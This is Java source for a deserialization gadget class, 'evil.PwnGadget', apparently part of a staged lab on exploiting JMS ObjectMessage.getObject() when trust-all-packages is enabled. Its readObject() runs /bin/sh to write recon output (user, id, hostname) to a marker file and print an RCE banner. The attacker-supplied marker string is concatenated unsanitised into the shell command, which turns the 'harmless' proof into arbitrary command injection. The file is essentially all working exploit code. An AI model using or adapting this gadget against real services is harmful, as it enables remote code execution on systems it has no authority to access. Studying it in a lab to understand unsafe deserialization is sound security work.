package evil;

import java.io.IOException;
import java.io.ObjectInputStream;
import java.io.Serializable;

/**
 * A benign proof-of-execution gadget.
 *
 * The ONLY dangerous thing it does is run a harmless command (write a marker
 * file + print a banner) from inside readObject(). If that command runs, it
 * proves that ObjectMessage.getObject() executed attacker-controlled code
 * during deserialization — i.e. the sink is a true code-execution primitive,
 * not just a data-parsing bug.
 *
 * Note on classpath: for THIS gadget to run, the class must resolve on the
 * consumer. That is fine for Level 1 — the goal here is to prove the SINK
 * behaviour and that setTrustAllPackages(true) is the gate that lets a
 * non-JMS class through. Level 2 (the c3p0 chain) removes even this
 * assumption by requiring only the jars the service already ships.
 */
public class PwnGadget implements Serializable {

    private static final long serialVersionUID = 1L;

    // carried so the attacker can parameterise the "command" over the wire
    private final String marker;

    public PwnGadget(String marker) {
        this.marker = marker;
    }

    private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {
        in.defaultReadObject();
        try {
            String out = "/tmp/pwned/marker.txt";
            String[] cmd = {
                "/bin/sh", "-c",
                "echo '===== RCE PROOF: code executed during ObjectMessage.getObject() =====' >  " + out + "; " +
                "echo 'marker      : " + marker + "'          >> " + out + "; " +
                "echo 'whoami      : '$(id -un)               >> " + out + "; " +
                "echo 'id          : '$(id)                   >> " + out + "; " +
                "echo 'hostname    : '$(hostname)             >> " + out + "; " +
                "echo 'date        : '$(date -u)              >> " + out + "; " +
                "echo 'cwd         : '$(pwd)                  >> " + out
            };
            Runtime.getRuntime().exec(cmd).waitFor();

            System.out.println();
            System.out.println("  ####################################################################");
            System.out.println("  #  ARBITRARY CODE EXECUTED FROM INSIDE getObject() DESERIALIZATION #");
            System.out.println("  #  gadget class : evil.PwnGadget                                    #");
            System.out.println("  #  marker       : " + marker);
            System.out.println("  #  wrote proof  : /tmp/pwned/marker.txt                             #");
            System.out.println("  ####################################################################");
            System.out.println();
        } catch (Exception e) {
            // benign
        }
    }
}
